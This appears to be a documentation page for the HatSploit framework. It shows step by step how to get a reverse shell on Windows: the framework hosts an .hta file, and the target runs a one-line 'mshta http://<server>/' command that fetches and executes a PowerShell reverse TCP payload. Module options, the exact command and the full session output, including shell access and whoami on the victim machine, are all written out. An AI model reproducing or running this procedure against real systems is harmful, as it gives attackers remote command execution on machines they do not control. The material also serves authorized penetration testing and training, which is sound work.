HatSploit Framework has the ability to exploit Windows through one-line command entered in the command prompt (`cmd.exe`). This is a very simple method to obtain reverse shell with Windows machine, HatSploit starts http server and hosts `*.hta` file on it, after this, all we need from a target is to run `mshta http://<server>/`. After this, HatSploit will send the payload we specified in the module to the target (learn about payloads here - [[HatSploit Payloads]]).

## Practising

So, let's use `exploit/windows/handler/mshta_reverse_http` module to start server and host our `*.hta` file. Run the `show options` command to see all possible options to fill in.

```
(hsf)> use exploit/windows/handler/mshta_reverse_http
[*] Using default payload windows/generic/powershell_reverse_tcp...
(hsf: exploit: Windows mshta.exe Reverse HTTP Handler)> show options
 
Module Options (exploit/windows/handler/mshta_reverse_http):
 
    Option     Value                                     Required    Description                            
    ------     -----                                     --------    -----------                            
    BLINDER    no                                        no          Use Blinder.                           
    LHOST      0.0.0.0                                   yes         Local host to listen on.               
    LPORT      8888                                      yes         Local port to listen on.               
    PAYLOAD    windows/generic/powershell_reverse_tcp    yes         Payload to use.                        
    SRVHOST    0.0.0.0                                   yes         Local host to start HTTP server on.    
    SRVPORT    8080                                      yes         Local port to start HTTP server on.    
    URLPATH    /                                         yes         File path on server.                   
 
 
Payload Options (windows/generic/powershell_reverse_tcp):
 
    Option    Value           Required    Description                
    ------    -----           --------    -----------                
    RHOST     192.168.1.95    yes         Remote host to connect.    
    RPORT     8888            yes         Remote port to connect.    

(hsf: exploit: Windows mshta.exe Reverse HTTP Handler)>
```

Lucky, as you can see, we use `windows/generic/powershell_reverse_tcp` pre-configured by the module payload. This payload will be sent by the module to establish a PowerShell reverse tcp shell with our HatSploit, and we'll get the session opened.

Now we should just execute the `run` command to start our http server and wait for connections. For our module config, `mshta` command will look like this - `mshta http://192.168.1.95:8080/`

After this command is executed, we will get the session.

```
(hsf: exploit: Windows mshta.exe Reverse HTTP Handler)> run

[*] Starting HTTP listener on port 8080...
[*] Starting TCP listener on port 8888...
[*] Establishing connection (192.168.1.95:49275 -> 0.0.0.0:8080)...
[*] Sending payload stage (1729 bytes)...
[*] Establishing connection (192.168.1.95:49276 -> 0.0.0.0:8888)...
[+] Shell session 0 opened at 2021-12-24 01:38:23 MSK!
[*] Interacting with session 0...
[i] Type quit to stop interaction.

Microsoft Windows [Version 6.1.7601]
(c) Microsoft Corporation (Microsoft Corp.), 2009. All rights reserved.

C:\Users\FELIX>whoami
whoami
felix-pb\felix

C:\Users\FELIX> quit
[+] Exploit module completed!
(hsf: exploit: Windows mshta.exe Reverse HTTP Handler)>
```

Let's check that this works correctly. I'll spawn an interactive connection with the session we obtained after the payload executed.

```
(hsf: exploit: Windows mshta.exe Reverse HTTP Handler)> sessions -l
 
Opened Sessions:
 
    ID    Platform    Architecture    Type     Host            Port
    --    --------    ------------    ----     ----            ----
    0     windows     generic         shell    192.168.1.95    8888
 
(hsf: exploit: Windows mshta.exe Reverse HTTP Handler)> sessions -i 0
[*] Interacting with session 0...
[i] Type quit to stop interaction.

C:\Users\FELIX>
```